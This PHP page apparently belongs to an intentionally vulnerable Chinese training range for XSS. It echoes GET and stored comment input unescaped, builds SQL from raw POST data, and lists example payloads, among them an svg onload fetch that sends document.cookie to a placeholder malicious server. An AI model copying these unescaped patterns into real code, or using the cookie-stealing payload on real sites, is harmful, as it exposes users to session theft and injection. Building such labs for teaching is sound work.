<?php
session_start();
require_once '../config.php';

// XSS 漏洞模块
$msg = '';
$name = '';

// ====== 反射型XSS ======
if (isset($_GET['name'])) {
    $name = $_GET['name'];  // 未过滤直接输出！
}

// ====== 存储型XSS ======
if (isset($_POST['comment']) && isset($_POST['submit'])) {
    $comment = $_POST['comment']; // 未过滤！
    $sql = "INSERT INTO posts (title, content, author_id) VALUES ('XSS评论', '$comment', {$_SESSION['user_id']})";
    $conn->query($sql);
    $msg = "评论已提交！";
}
?>
<!DOCTYPE html>
<html lang="zh-CN">
<head><meta charset="UTF-8"><title>📜 XSS跨站脚本 - 靶场</title>
<link rel="stylesheet" href="../assets/style.css">
</head>
<body>
<div class="container">
    <h1>📜 XSS跨站脚本</h1>
    <div class="vuln-card">
        <h2>📖 漏洞类型</h2>
        <ul>
            <li><strong>反射型XSS：</strong>name参数直接输出到页面</li>
            <li><strong>存储型XSS：</strong>评论内容存入数据库，所有用户可见</li>
            <li><strong>DOM型XSS：</strong>通过URL片段操作DOM</li>
        </ul>
    </div>

    <!-- 反射型XSS -->
    <div class="section">
        <h2>🪞 反射型XSS</h2>
        <form method="GET" style="margin:10px 0;">
            <input type="text" name="name" placeholder="请输入你的名字" style="padding:8px;width:250px;">
            <button type="submit">提交</button>
        </form>
        <?php if ($name): ?>
        <div class="code-block">
            <p>你好，<strong><?= $name ?></strong>！</p>
            <p><small>👆 上方直接输出了未经转义的用户输入</small></p>
        </div>
        <?php endif; ?>
        <div class="exploit-box">
            <h3>💥 EXP</h3>
            <pre>?name=&lt;script&gt;alert('XSS')&lt;/script&gt;
?name=&lt;img src=x onerror=alert(1)&gt;
?name=&lt;svg onload=fetch('http://恶意服务器/steal?c='+document.cookie)&gt;</pre>
        </div>
    </div>

    <!-- 存储型XSS -->
    <div class="section">
        <h2>💾 存储型XSS</h2>
        <form method="POST" style="margin:10px 0;">
            <textarea name="comment" placeholder="输入评论..." style="width:400px;height:80px;padding:8px;"></textarea><br>
            <button type="submit" name="submit">提交评论</button>
        </form>
        <?php if ($msg): ?><div style="color:#00ff88;"><?= $msg ?></div><?php endif; ?>

        <h3>💬 已有评论</h3>
        <?php
        $comments = $conn->query("SELECT content, created_at FROM posts WHERE title='XSS评论' ORDER BY created_at DESC LIMIT 10");
        if ($comments && $comments->num_rows > 0):
            while($c = $comments->fetch_assoc()):
        ?>
        <div style="background:#0a0e17;padding:10px;margin:5px 0;border-radius:6px;border-left:3px solid #ffaa00;">
            <div style="font-size:12px;color:#667788;"><?= $c['created_at'] ?></div>
            <div><?= $c['content'] /* 未转义！ */ ?></div>
        </div>
        <?php endwhile; endif; ?>
    </div>

    <p><a href="../">← 返回首页</a></p>
</div>
</body>
</html>
